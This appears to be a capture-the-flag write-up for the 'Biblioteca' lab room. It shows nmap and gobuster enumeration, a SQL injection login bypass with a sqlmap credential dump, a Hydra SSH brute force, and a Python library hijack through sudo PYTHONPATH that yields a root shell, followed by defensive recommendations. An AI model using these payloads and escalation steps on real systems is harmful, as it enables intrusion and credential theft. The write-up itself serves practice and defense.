# Biblioteca

This CTF room explores a "library hijacking". It provides a target Lab Machine & AttackBox machine and asks "what is the user flag & root flag?" 
<br/>For faster CTF context purposes, used noisy options like "-p-" all ports param.
<br/>Added defense recommendations for library hijacking in the conclusion at the bottom, with additional options for Java/JVM set ups.      


#### Q: What is the user flag?
A: THM{G0O************************************}


```bash 
nmap -sC -sV -vvv -p- -oN bibliotec.nmap 10.66.152.33

Starting Nmap 7.94SVN ( https://nmap.org ) at 2026-12-03 04:41 UTC
#...
Scanning 10.66.152.33 [4 ports]
#...
Initiating SYN Stealth Scan at 04:41
Scanning ip-10-66-152-33.ec2.internal (10.66.152.33) [65535 ports]
Discovered open port 22/tcp on 10.66.152.33
Discovered open port 8000/tcp on 10.66.152.33
Completed SYN Stealth Scan at 04:41, 4.35s elapsed (65535 total ports)
#...
Nmap scan report for ip-10-66-152-33.ec2.internal (10.66.152.33)
Host is up, received echo-reply ttl 64 (0.0054s latency).
Scanned at 2026-12-03 04:41:07 UTC for 11s
Not shown: 65533 closed tcp ports (reset)
PORT     STATE SERVICE REASON         VERSION
22/tcp   open  ssh     syn-ack ttl 64 OpenSSH 8.2p1 Ubuntu 4ubuntu0.13 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   3072 d6:6d:e6:01:..:52:80:f2:fe:..:df:..:db:1e:38:93 (RSA)
| ssh-rsa AAAAB.......
|   256 5c:32:2c:38:41:a2:4f:4d:bd:e9:56:90:fd:87:0d:ef (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNo......
|   256 cd:ca:15:9f:5c:b2:34:c8:08:86:2f:..:00:9a:..:cd (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIBnkIuZtl74lM8.....
8000/tcp open  http    syn-ack ttl 64 Werkzeug httpd 2.0.2 (Python 3.8.10)
| http-methods: 
|_  Supported Methods: OPTIONS GET HEAD
|_http-title:  Login 
|_http-server-header: Werkzeug/2.0.2 Python/3.8.10
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel
#...
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 12.37 seconds
           Raw packets sent: 65539 (2.884MB) | Rcvd: 65536 (2.621MB)

```


The above Nmap scan showed me there's a web server running on open port 8000: 
```bash 
curl -s http://10.66.152.33:8000

<html>
#...    
	<body></br></br></br></br></br>
		<div align="center">
		<div align="center" class="border">
			<div class="header">
				<h1 class="word">Login</h1>
			</div></br></br></br>
			<h2 class="word">
				<form action="/login" method="post">
				<div class="msg"></div>
					<input id="username" name="username" type="text" placeholder="Enter Your Username" class="textbox"/></br></br>
					<input id="password" name="password" type="password" placeholder="Enter Your Password" class="textbox"/></br></br></br>
					<input type="submit" class="btn" value="Sign In"></br></br>
				</form>
			</h2>
			<p class="bottom">Dont't have an account? <a class="bottom" href="/register"> Sign Up here</a></p>
		</div>
		</div>
	</body>
</html>
```

The above shows us there're othjer pages like /login and /register. Running gobuster to enumerate further. 
```bash 
gobuster dir -w /usr/share/wordlists/dirb/common.txt -u http://10.66.152.33:8000/ -v | less
#...
^MESC[2KFound: /login                (Status: 200) [Size: 856]
#...
^MESC[2KFound: /logout               (Status: 302) [Size: 218] [--> http://10.66.152.33:8000/login]
#...
^MESC[2KFound: /register             (Status: 200) [Size: 964]


dirb http://10.66.152.33:8000/ 

-----------------
DIRB v2.22    
By The Dark Raver
-----------------

START_TIME: Thu Dec  3 05:03:13 2026
URL_BASE: http://10.66.152.33:8000/
WORDLIST_FILES: /usr/share/dirb/wordlists/common.txt

-----------------

GENERATED WORDS: 4612                                                          

---- Scanning URL: http://10.66.152.33:8000/ ----
+ http://10.66.152.33:8000/login (CODE:200|SIZE:856)                                                                      
+ http://10.66.152.33:8000/logout (CODE:302|SIZE:218)                                                                     
+ http://10.66.152.33:8000/register (CODE:200|SIZE:964)                                                                   
                                                                                                                          
-----------------
END_TIME: Thu Dec  3 05:03:20 2026
DOWNLOADED: 4612 - FOUND: 3

```

CyberChef > Flask Session Decode: 
```bash
session=eyJpZCI6MiwibG9nZ2VkaW4iOnRydWUsInVzZXJuYW1lIjoiVGVzdCJ9.axD67A.sy4OA4wsLPKBvQAdhTuICC_qX6c
{
    "id": 2,
    "loggedin": true,
    "username": "Test"
}
```

Tried entering some basic SQL Injection code into the /login form fields: 
```sql 
username	' OR 1=1 -- -
password	 
```

```bash
POST /login HTTP/1.1
Host: 10.66.152.33:8000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:159.0) Gecko/20100101 Firefox/159.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.9
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded
Content-Length: 36
Origin: http://10.66.152.33:8000
Connection: keep-alive
Referer: http://10.66.152.33:8000/login
Upgrade-Insecure-Requests: 1
Priority: u=0, i

username=%27+OR+1%3D1+--+-&password=
```
That enabled me to login as an other user with username="smokey".  

```bash 
session { 	
    httpOnly	true
    path	"/"
    value	"eyJpZCI6MSwibG9nZ2VkaW4iOnRydWUsInVzZXJuYW1lIjoic21va2V5In0.axEAIw.WMYF-tYGo8Vw_mMQ3HRbIbiuoAI"
} 
```
Used CyberChef > Flask Session Decode on the session value: 
```bash
eyJpZCI6MSwibG9nZ2VkaW4iOnRydWUsInVzZXJuYW1lIjoic21va2V5In0.axEAIw.WMYF-tYGo8Vw_mMQ3HRbIbiuoAI
{
    "id": 1,
    "loggedin": true,
    "username": "smokey"
}
```

```bash 
sqlmap -u 'http://10.66.154.108:8000/login' --data='username=smokey&password=x' -p username --batch -D website --search -C user,pass

#...
sqlmap resumed the following injection point(s) from stored session:
---
Parameter: username (POST)
    Type: time-based blind
    Title: MySQL >= 5.0.12 AND time-based blind (query SLEEP)
    Payload: username=smokey' AND (SELECT 7704 FROM (SELECT(SLEEP(5)))GSXy) AND 'LkkO'='LkkO&password=x

    Type: UNION query
    Title: Generic UNION query (NULL) - 4 columns
    Payload: username=-9289' UNION ALL SELECT NULL,CONCAT(0x7178787671,0x766d6178454659756b70515873646c636c6c4f614f7a615245645341544a49635254467171726a6b,0x71716a7171),NULL,NULL-- -&password=x
---
[07:14:20] [INFO] the back-end DBMS is MySQL
back-end DBMS: MySQL >= 5.0.12
do you want sqlmap to consider provided column(s):
[1] as LIKE column names (default)
[2] as exact column names
> 1
[07:14:20] [INFO] searching columns LIKE 'user' in database 'website'
[07:14:20] [INFO] fetching columns LIKE 'user' for table 'users' in database 'website'
[07:14:20] [INFO] searching columns LIKE 'pass' in database 'website'
[07:14:20] [INFO] fetching columns LIKE 'pass' for table 'users' in database 'website'
columns LIKE 'pass' were found in the following databases:
Database: website
Table: users
[1 column]
+----------+--------------+
| Column   | Type         |
+----------+--------------+
| password | varchar(255) |
+----------+--------------+

do you want to dump found column(s) entries? [Y/n] Y
which database(s)?
[a]ll (default)
[website]
[q]uit
> a
which table(s) of database 'website'?
[a]ll (default)
[users]
[s]kip
[q]uit
> a
[07:14:20] [INFO] fetching entries of column(s) 'password,username' for table 'users' in database 'website'
Database: website
Table: users
[1 entry]
+----------+----------------+
| username | password       |
+----------+----------------+
| smokey   | Xx_XxxxxXxXxxx |
+----------+----------------+

[07:14:20] [INFO] table 'website.users' dumped to CSV file '/root/.local/share/sqlmap/output/10.66.154.108/dump/website/users.csv'
[07:14:20] [INFO] fetched data logged to text files under '/root/.local/share/sqlmap/output/10.66.154.108'
```

SSH into the lab machine target as "smokey" 
<!-- Mx_xxxxxxxxxx -->

```bash 
ssh smokey@10.66.151.191
#...
smokey@ip-10-66-151-191:~$ whoami
smokey
smokey@ip-10-66-151-191:~$ pwd
/home/smokey
smokey@ip-10-66-151-191:~$ id
uid=1000(smokey) gid=1000(smokey) groups=1000(smokey)
smokey@ip-10-66-151-191:/home$ cd hazel
smokey@ip-10-66-151-191:/home/hazel$ ls -la
total 32
drwxr-xr-x 3 root  root  4096 Mar  2  2022 .
drwxr-xr-x 5 root  root  4096 Dec  3 23:58 ..
lrwxrwxrwx 1 root  root     9 Dec  7  2021 .bash_history -> /dev/null
-rw-r--r-- 1 hazel hazel  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 hazel hazel 3771 Feb 25  2020 .bashrc
drwx------ 2 hazel hazel 4096 Dec  7  2021 .cache
-rw-r----- 1 root  hazel  497 Dec  7  2021 hasher.py
-rw-r--r-- 1 hazel hazel  807 Feb 25  2020 .profile
-rw-r----- 1 root  hazel   45 Mar  2  2022 user.txt
-rw------- 1 hazel hazel    0 Dec  7  2021 .viminfo
smokey@ip-10-66-151-191:/home/hazel$ cat user.txt
cat: user.txt: Permission denied
smokey@ip-10-66-151-191:/home/hazel$ cd ../ubuntu
smokey@ip-10-66-151-191:/home/ubuntu$ ls -la
total 24
drwxr-xr-x 3 ubuntu ubuntu 4096 Dec  3 23:58 .
drwxr-xr-x 5 root   root   4096 Dec  3 23:58 ..
-rw-r--r-- 1 ubuntu ubuntu  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 ubuntu ubuntu 3771 Feb 25  2020 .bashrc
-rw-r--r-- 1 ubuntu ubuntu  807 Feb 25  2020 .profile
drwx------ 2 ubuntu ubuntu 4096 Dec  3 23:58 .ssh
```


Since, user.txt (the likely location of the User flag) is under hazel's folder and has hazels' (or her group's) read permissions, I looked for hazel's credentials using sqlmap: 

```bash 
sqlmap -u 'http://10.66.151.191:8000/login' --data='username=hazel&password=x' -p username --batch -D website --search -C user,pass
```

Next I searched around and found a way to brute force hazel's SSH credentials with Hydra, from AttackBox: 
```bash 
hydra -l hazel -P /usr/share/wordlists/rockyou.txt 10.66.132.234 ssh
#...
[DATA] attacking ssh://10.66.132.234:22/
[STATUS] 151.00 tries/min, 151 tries in 00:01h, 14344248 to do in 1583:16h, 15 active
#...
[22][ssh] host: 10.66.132.234   login: hazel   password: *******
1 of 1 target successfully completed, 1 valid password found
#...
```

Now back to connecting via SSH on port 22 using the password provided by Hydra:
```bash 
ssh hazel@10.66.132.234
#...
hazel@ip-10-66-132-234:~$ id
uid=1001(hazel) gid=1001(hazel) groups=1001(hazel)
hazel@ip-10-66-132-234:~$ pwd
/home/hazel
hazel@ip-10-66-132-234:~$ ls -la
total 32
drwxr-xr-x 3 root  root  4096 Mar  2  2022 .
drwxr-xr-x 5 root  root  4096 Dec  4 06:24 ..
lrwxrwxrwx 1 root  root     9 s Dec  7  2021 .bash_history -> /dev/null
-rw-r--r-- 1 hazel hazel  220 Feb 25  2020 .bash_logout
-rw-r--r-- 1 hazel hazel 3771 Feb 25  2020 .bashrc
drwx------ 2 hazel hazel 4096 Dec  7  2021 .cache
-rw-r----- 1 root  hazel  497 Dec  7  2021 hasher.py
-rw-r--r-- 1 hazel hazel  807 Feb 25  2020 .profile
-rw-r----- 1 root  hazel   45 Mar  2  2022 user.txt
-rw------- 1 hazel hazel    0 Dec  7  2021 .viminfo
hazel@ip-10-66-132-234:~$ cat user.txt

THM{G0O************************************}
```
<br />

Side note: the web app running on 8000 has hardcoded credentials - API Key and MySQL password. This can be observed by opening app.py in less or another text editor while logged into SSH as hazel:  
```bash 
ssh hazel@10.66.132.234
#...
cd /var/opt/app
ls -la 
hazel@ip-10-66-132-234:/var/opt/app$ less app.py

```
<br />


#### Q: What is the root flag?
A: THM{Py***********************}

```bash 
ssh hazel@10.66.132.234
#...
hazel@ip-10-66-132-234:~$ sudo -l

Matching Defaults entries for hazel on ip-10-66-132-234:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User hazel may run the following commands on ip-10-66-132-234:
    (root) SETENV: NOPASSWD: /usr/bin/python3 /home/hazel/hasher.py

hazel@ip-10-66-132-234:~$ cat /home/hazel/hasher.py

#snippet of python code inside hasher.py: 
import hashlib.py 

def hashing(passw):
    md5 = hashlib.md5(passw.encode())
#... 
```

Did some searching on what the above allows me to do. One approach was to try library hijacking. To do so, I had to make a copy of the library file used by hasher.py: "import hashlib.py". Then replace it's contents with python code that launches a bash shell, ran python3 while specifying the first directory for python to check for hashlib.py (my version) to execute. 

```bash 
#first, found the hashlib.py location 
hazel@ip-10-66-176-169:~$ find / -name hashlib.py 2>/dev/null

/snap/core20/1361/usr/lib/python3.8/hashlib.py
/snap/core20/1270/usr/lib/python3.8/hashlib.py
/snap/core18/2284/usr/lib/python3.6/hashlib.py
/snap/core18/2855/usr/lib/python3.6/hashlib.py
/usr/lib/python3/dist-packages/landscape/lib/hashlib.py
/usr/lib/python3/dist-packages/nacl/hashlib.py
/usr/lib/python3.8/hashlib.py

hazel@ip-10-66-176-169:~$ /usr/bin/python3 -c 'import hashlib; print(hashlib.__file__)'
/usr/lib/python3.8/hashlib.py
```
Since the "sudo -l" command for hazel (above) showed that hazel can run /usr/bin/python3 as sudo, I'm picking  
/usr/lib/python3.8/hashlib.py out of the returned results above. Confirmed this with the print command above. 

```bash 
#then made a copy of it in /tmp: 
hazel@ip-10-66-176-169:~$ cp /usr/lib/python3.8/hashlib.py /tmp
hazel@ip-10-66-176-169:~$ nano /tmp/hashlib.py 
#removed original contents of hashlib.py
#...

#confirmed new contents in modified version of hashlib.py: 
hazel@ip-10-66-176-169:~$ cat /tmp/hashlib.py 
import pty 

pty.spaw("/bin/bash")
```

Next, tried running the hasher.py script that user hazel has "sudo" access to while specifying the /tmp location for python3 to use when looking for hashlib.py: 
```bash 
hazel@ip-10-66-176-169:~$ sudo PYTHONPATH=/tmp/ /usr/bin/python3 /home/hazel/hasher.py 

root@ip-10-66-176-169:/home/hazel# whoami
root
root@ip-10-66-176-169:/home/hazel# id
uid=0(root) gid=0(root) groups=0(root)

root@ip-10-66-176-169:/home/ubuntu# cd /root/
root@ip-10-66-176-169:~# ls -la
total 32
drwx------  5 root root 4096 Mar  2  2022 .
drwxr-xr-x 19 root root 4096 Dec  4 18:13 ..
#...
-rw-r-----  1 root root   31 Mar  2  2022 root.txt
drwxr-xr-x  3 root root 4096 Dec  7  2021 snap
drwx------  2 root root 4096 Dec  7  2021 .ssh
-rw-------  1 root root    0 Mar  2  2022 .viminfo
root@ip-10-66-176-169:~# cat root.txt

THM{Py***********************}
```

## Conclusion 

The key weakness was allowing privileged code invocation to accept environment settings that could redirect code-level module imports. 

### To defend against library hijacking, I'd recommend 

Removing unnecessary environment control from privileged commands:

- avoid broad sudo rules that let users run arbitrary scripts as root,  
- don’t preserve import- or loader-related variables such as PYTHONPATH unless there's a specific justified need
- make privileged scripts, their parent directories, virtual environments, installed packages, and programming language startup/configuration files writable only by administrators, 
- Don’t grant SETENV for code interpreters or compilers, 
- use predictable, trusted library locations  
- keep application and library directories non-writable by ordinary users.


Earlier this year, Calif Research was quoted as estimating that 90% of the Fortune 500 companies are using Java / JVM  (<a href="https://futurism.com/artificial-intelligence/ai-breaking-software-powers-world" target="_blank">Futurism</a>, <a href="https://www.nytimes.com/2026/11/17/us/politics/ai-security-bug-java.html">NY Times</a>). 
If that's accurate, some JVM environment recommendations to defend against the possibility of library hijaking:  
- don't include directories non-admin users can write to when specifying values for -cp/-classpath, CLASSPATH, and --module-path,
- specify -cp/-classpath as a fixed, absolute value, 
- double check any code that uses dynamic loading - audit URLClassLoader, ServiceLoader, reflection-based loading, JNI System.load/System.loadLibrary, and any code that builds class names or paths from input,  
- Maven: consider using the <a href="https://www.baeldung.com/maven-enforcer-plugin" target="_blank">maven-enforcer-plugin</a> to <a href="https://maven.apache.org/enforcer/enforcer-rules/requireNoRepositories.html" target="_blank">restrict repositories</a>, and 
<br />set the <a href="https://maven.apache.org/enforcer/enforcer-rules/requireFileChecksum.html" target="_blank">checksum policy</a> to fail so mismatched artifacts stop the build, 
- Gradle: look into enabling dependency verification with <a href="https://docs.gradle.org/current/userguide/securing_dependencies.html" target="_blank">gradle/verification-metadata.xml</a> so artifact hashes and signatures are checked.


















